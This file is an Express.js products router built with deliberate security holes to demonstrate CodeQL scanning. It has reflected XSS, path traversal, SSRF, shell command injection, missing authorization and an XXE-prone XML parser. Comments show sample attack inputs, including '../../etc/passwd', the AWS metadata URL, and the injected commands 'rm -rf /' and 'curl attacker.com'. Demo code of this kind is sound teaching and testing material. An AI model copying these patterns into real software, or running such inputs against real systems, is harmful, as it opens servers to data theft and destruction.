// routes/products.js
// 🚨 INTENTIONAL VULNERABILITIES for GHAS CodeQL demonstration

const express = require('express');
const router = express.Router();
const axios = require('axios');
const fs = require('fs');
const path = require('path');
const { exec } = require('child_process');

// ------------------------------------------------------------------
// GET /api/products/search
// 🚨 CodeQL: Reflected XSS — user input echoed without sanitization
// ------------------------------------------------------------------
router.get('/search', (req, res) => {
  const { q, category } = req.query;

  // 🚨 XSS: User input reflected directly into HTML response
  // CodeQL rule: js/reflected-xss
  const html = `
    <html>
      <body>
        <h1>Search Results for: ${q}</h1>
        <p>Category: ${category}</p>
        <p>No products found matching your query.</p>
      </body>
    </html>
  `;

  res.send(html);
});

// ------------------------------------------------------------------
// GET /api/products/image
// 🚨 CodeQL: Path Traversal — user controls file path
// ------------------------------------------------------------------
router.get('/image', (req, res) => {
  const { filename } = req.query;

  // 🚨 CRITICAL: Path traversal — attacker can read /etc/passwd via ../../etc/passwd
  // CodeQL rule: js/path-injection
  const filePath = path.join(__dirname, '../../public/images', filename);

  if (!fs.existsSync(filePath)) {
    return res.status(404).json({ error: 'File not found' });
  }

  res.sendFile(filePath);
});

// ------------------------------------------------------------------
// POST /api/products/fetch-meta
// 🚨 CodeQL: SSRF — server fetches URL supplied by user
// ------------------------------------------------------------------
router.post('/fetch-meta', async (req, res) => {
  const { url } = req.body;

  try {
    // 🚨 SSRF: No URL validation — attacker can hit internal services
    // e.g., http://169.254.169.254/latest/meta-data/ (AWS metadata)
    // CodeQL rule: js/request-forgery
    const response = await axios.get(url, { timeout: 5000 });
    res.json({ data: response.data });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ------------------------------------------------------------------
// POST /api/products/generate-report
// 🚨 CodeQL: Command Injection — user input passed to shell
// ------------------------------------------------------------------
router.post('/generate-report', (req, res) => {
  const { productId, format } = req.body;

  // 🚨 CRITICAL: Command injection
  // Attacker can send format = "pdf; rm -rf /" or "pdf && curl attacker.com"
  // CodeQL rule: js/command-line-injection
  const command = `generate-report --id ${productId} --format ${format}`;

  exec(command, (error, stdout, stderr) => {
    if (error) {
      return res.status(500).json({ error: error.message, stderr });
    }
    res.json({ output: stdout });
  });
});

// ------------------------------------------------------------------
// GET /api/products/:id
// 🚨 CodeQL: IDOR — no authorization check, any user gets any product data
// ------------------------------------------------------------------
router.get('/:id', async (req, res) => {
  const { id } = req.params;

  // 🚨 No auth check — any authenticated (or even unauthenticated) user
  // can access any product's private data including cost/margins
  const product = {
    id,
    name: `Product ${id}`,
    price: 99.99,
    costPrice: 12.50,    // 🚨 Internal business data exposed
    supplierInfo: {      // 🚨 Sensitive supplier data exposed
      name: 'Supplier XYZ',
      contact: 'supplier@xyz.com',
      contractValue: 500000
    }
  };

  res.json(product);
});

// ------------------------------------------------------------------
// POST /api/products/xml-import
// 🚨 CodeQL: XXE (XML External Entity) Injection
// ------------------------------------------------------------------
router.post('/xml-import', (req, res) => {
  const xml2js = require('xml2js');
  const { xmlData } = req.body;

  // 🚨 XXE: xml2js with default settings can be vulnerable to XXE attacks
  // CodeQL rule: js/xml-injection
  const parser = new xml2js.Parser({
    explicitArray: false,
    // Missing: security options to disable external entities
  });

  parser.parseString(xmlData, (err, result) => {
    if (err) return res.status(400).json({ error: err.message });
    res.json({ data: result });
  });
});

module.exports = router;
